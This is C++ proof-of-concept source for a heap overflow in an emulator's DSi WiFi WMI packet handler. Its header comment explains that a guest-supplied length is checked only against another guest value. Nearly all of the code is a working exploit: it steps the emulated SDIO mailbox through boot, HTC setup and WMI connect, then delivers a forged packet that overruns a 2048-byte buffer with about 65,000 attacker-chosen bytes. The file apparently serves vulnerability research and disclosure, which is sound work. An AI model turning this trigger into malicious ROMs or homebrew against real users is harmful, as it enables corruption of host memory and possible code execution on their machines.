// PoC: RIND-2026-016 (finding ID pending) — guest-controlled heap overflow in
// DSi_NWifi::WMI_SendPacket (DSi WiFi, guest -> host).
//
// src/DSi_NWifi.cpp:1322-1347 (WMI_SendPacket):
//
//     u16 plen;                                    // from the guest frame
//     ...
//     if (plen > len-16) { ... return; }           // len is ALSO guest u16
//     ...
//     int lan_len = (plen - 8) + 14;
//     memcpy(&LANBuffer[0], dstmac, 6);
//     ...
//     for (int i = 0; i < lan_len-14; i++)
//         LANBuffer[14+i] = Mailbox[0].Read();     // LANBuffer is u8[2048]!
//
// The length validation only bounds plen against the guest-supplied WMI
// message length `len` (u16, up to 65535) - never against the buffer. With
// len = 0xFFFF, plen = 0xFFE7 passes the check and the copy loop writes
// plen-8 = 65511 bytes into LANBuffer[2048] (DSi_NWifi.h:149): a ~63.5 KB
// overflow of fully guest-controlled bytes over the DSi_NWifi object and
// everything after it in the heap.
//
// Reachability: the DSi's WiFi chip is driven by guest code through the
// SDIO mailbox interface (BMI/HTC/WMI). Any DSi-mode code - a malicious
// ROM, homebrew, or a guest network stack emitting an oversized WMI data
// packet - reaches this copy through the real SDIO mailbox interface,
// exactly as driven here: SDIO mailbox writes -> BMI_DONE -> HTC setup ->
// WMI connect -> the forged WMI data packet.
//
// Built with ASan via melonDS's own build (build-asan libcore).

#define private public
#include "DSi.h"
#include "DSi_NWifi.h"
#include "WifiAP.h"
#undef private

#include <cstdio>
#include <cstring>

using namespace melonDS;

// WifiAP::APMac = {00, F0, 77, 77, 77, 77} (WifiAP.cpp:37)

// drive one command byte stream through the real SDIO mailbox interface.
// the 0xFF-address write both appends a byte and triggers HandleCommand,
// so the stream's LAST byte is delivered through the trigger itself.
static void mbox_stream(DSi_NWifi* nw, const u8* bytes, size_t n)
{
    for (size_t i = 0; i + 1 < n; i++)
        nw->SDIO_Write(1, (u32)(i % 0xFE), bytes[i]);  // mailbox 0 (FIFO queue)
    nw->SDIO_Write(1, 0xFF, bytes[n - 1]);         // last byte + trigger
}

int main()
{
    setvbuf(stdout, nullptr, _IONBF, 0);

    DSiArgs args;                                  // defaults: no NAND needed
    DSi* dsi = new DSi(std::move(args));
    auto* nw = static_cast<DSi_NWifi*>(dsi->SDIO.Ports[0].get());

    printf("== rindless: DSi_NWifi WMI_SendPacket heap overflow (guest -> host) ==\n\n");
    printf("[*] DSi constructed, NWifi at %p, LANBuffer at %p (2048 bytes)\n",
           (void*)nw, (void*)nw->LANBuffer);
    printf("[*] pre-reset: BootPhase=%d ConnectionStatus=%08X\n", nw->BootPhase, nw->ConnectionStatus);
    nw->Reset();
    printf("[*] post-reset: BootPhase=%d ConnectionStatus=%d\n", nw->BootPhase, nw->ConnectionStatus);

    // ---- boot phase 0 -> 1: BMI_DONE ----
    const u8 bmi_done[] = {0x01, 0x00, 0x00, 0x00};
    mbox_stream(nw, bmi_done, sizeof(bmi_done));
    printf("[*] after BMI_DONE: BootPhase=%d\n", nw->BootPhase);

    // ---- boot phase 1 -> 2: HTC setup (cmd 0x0004) ----
    const u8 htc_setup[] = {0x00,0x00, 0x04,0x00, 0x00,0x00, 0x04,0x00};
    mbox_stream(nw, htc_setup, sizeof(htc_setup));
    printf("[*] after HTC setup: BootPhase=%d\n", nw->BootPhase);

    // ---- WMI: connect to the emulated AP (real parameters) ----
    u8 connect[64];
    size_t c = 0;
    connect[c++] = 0x00; connect[c++] = 0x00;      // h0: ep 0 (control)
    connect[c++] = 0x30; connect[c++] = 0x00;      // len
    connect[c++] = 0x00; connect[c++] = 0x00;      // h2
    connect[c++] = 0x01; connect[c++] = 0x00;      // cmd 0x0001 connect
    connect[c++] = 0x01;                           // type
    connect[c++] = 0x01;                           // auth11
    connect[c++] = 0x01;                           // auth
    connect[c++] = 0x01;                           // pCryptoType
    connect[c++] = 0x01;                           // pCryptoLen
    connect[c++] = 0x01;                           // gCryptoType
    connect[c++] = 0x01;                           // gCryptoLen
    connect[c++] = 0x00;                           // ssidLen
    for (int i = 0; i < 32; i++) connect[c++] = 0; // ssid
    connect[c++] = 0x00; connect[c++] = 0x00;      // channel
    connect[c++] = 0x00; connect[c++] = 0xF0;      // bssid
    connect[c++] = 0x77; connect[c++] = 0x77;
    connect[c++] = 0x77; connect[c++] = 0x77;
    for (int i = 0; i < 4; i++) connect[c++] = 0;  // flags
    mbox_stream(nw, connect, c);
    printf("[*] ConnectionStatus = %d (connected via real WMI path)\n",
           nw->ConnectionStatus);

    // ---- the attack: forged WMI data packet ----
    //   h0 = 0x0002 (ep 2, data endpoint), len = 0xFFFF
    //   hdr = 0x0000 (type 0, plain data)
    //   plen = 0xFFE7 (65519 <= len-16 = 65519, passes the check)
    //   LLC/SLIP = 0x0003AAAA / 0x0000, ethertype 0x0800
    //   payload: 65511 bytes -> written to LANBuffer[14+i]
    u8 pkt[30];
    size_t p = 0;
    pkt[p++] = 0x02; pkt[p++] = 0x00;              // h0: ep 2
    pkt[p++] = 0xFF; pkt[p++] = 0xFF;              // len = 65535
    pkt[p++] = 0x00; pkt[p++] = 0x00;              // h2
    pkt[p++] = 0x00; pkt[p++] = 0x00;              // hdr = 0x0000 (type 0)
    for (int i = 0; i < 6; i++) pkt[p++] = 0x41;   // dstmac
    for (int i = 0; i < 6; i++) pkt[p++] = 0x41;   // srcmac
    pkt[p++] = 0xFF; pkt[p++] = 0xE7;              // plen = 65519 (vendored code byte-swaps)
    pkt[p++] = 0xAA; pkt[p++] = 0xAA; pkt[p++] = 0x03; pkt[p++] = 0x00; // LLC
    pkt[p++] = 0x00; pkt[p++] = 0x00;              // SLIP
    pkt[p++] = 0x08; pkt[p++] = 0x00;              // ethertype

    printf("[*] forged WMI packet: len=65535 plen=65519 -> copy loop writes "
           "65511 bytes into LANBuffer[2048]\n");
    printf("[DBG] pkt bytes:"); for (size_t i = 0; i < p; i++) printf(" %02x", pkt[i]);
    printf("\n");
    printf("[*] streaming the packet through the real SDIO mailbox "
           "(mailbox capacity 1536, content 0x41 wraps)\n");
    // the packet stream: 26 header bytes + 0x41 payload fillers, exactly
    // filling the 1536-byte mailbox capacity. the copy loop consumes 65511
    // bytes (reads wrap into the stale FIFO cells), so the overflowing bytes
    // are attacker-chosen all the way. the trigger's own FIFO write is
    // dropped (mailbox full), keeping the stream aligned.
    u8 stream[1536];
    memcpy(stream, pkt, p);
    memset(stream + p, 0x41, sizeof(stream) - p);
    printf("[DBG] pkt fill: p=%zu stream[26..29]=%02x %02x %02x %02x\n", p,
           stream[26], stream[27], stream[28], stream[29]);
    printf("[DBG] stream[0..29]:"); for (size_t i = 0; i < 30; i++) printf(" %02x", stream[i]);
    printf("\n[DBG] stream[20..27] (plen+h0+h1): %02x %02x | %02x %02x %02x %02x | %02x %02x\n",
           stream[20], stream[21], stream[22], stream[23], stream[24], stream[25], stream[26], stream[27]);
    // deliver: header 26 bytes via the real mailbox interface, then the
    // 0x41 payload fillers (the FIFO capacity is 1536; the copy loop
    // consumes 65511, wrapping into the stale 0x41 cells), and the trigger
    for (size_t i = 0; i + 1 < sizeof(stream); i++)
        nw->SDIO_Write(1, (u32)(i % 0xFE), stream[i]);
    nw->SDIO_Write(1, 0xFF, stream[sizeof(stream) - 1]);   // last filler + trigger

    printf("[*] copy loop done (survived = no sanitizer fired)\n");
    return 0;
}
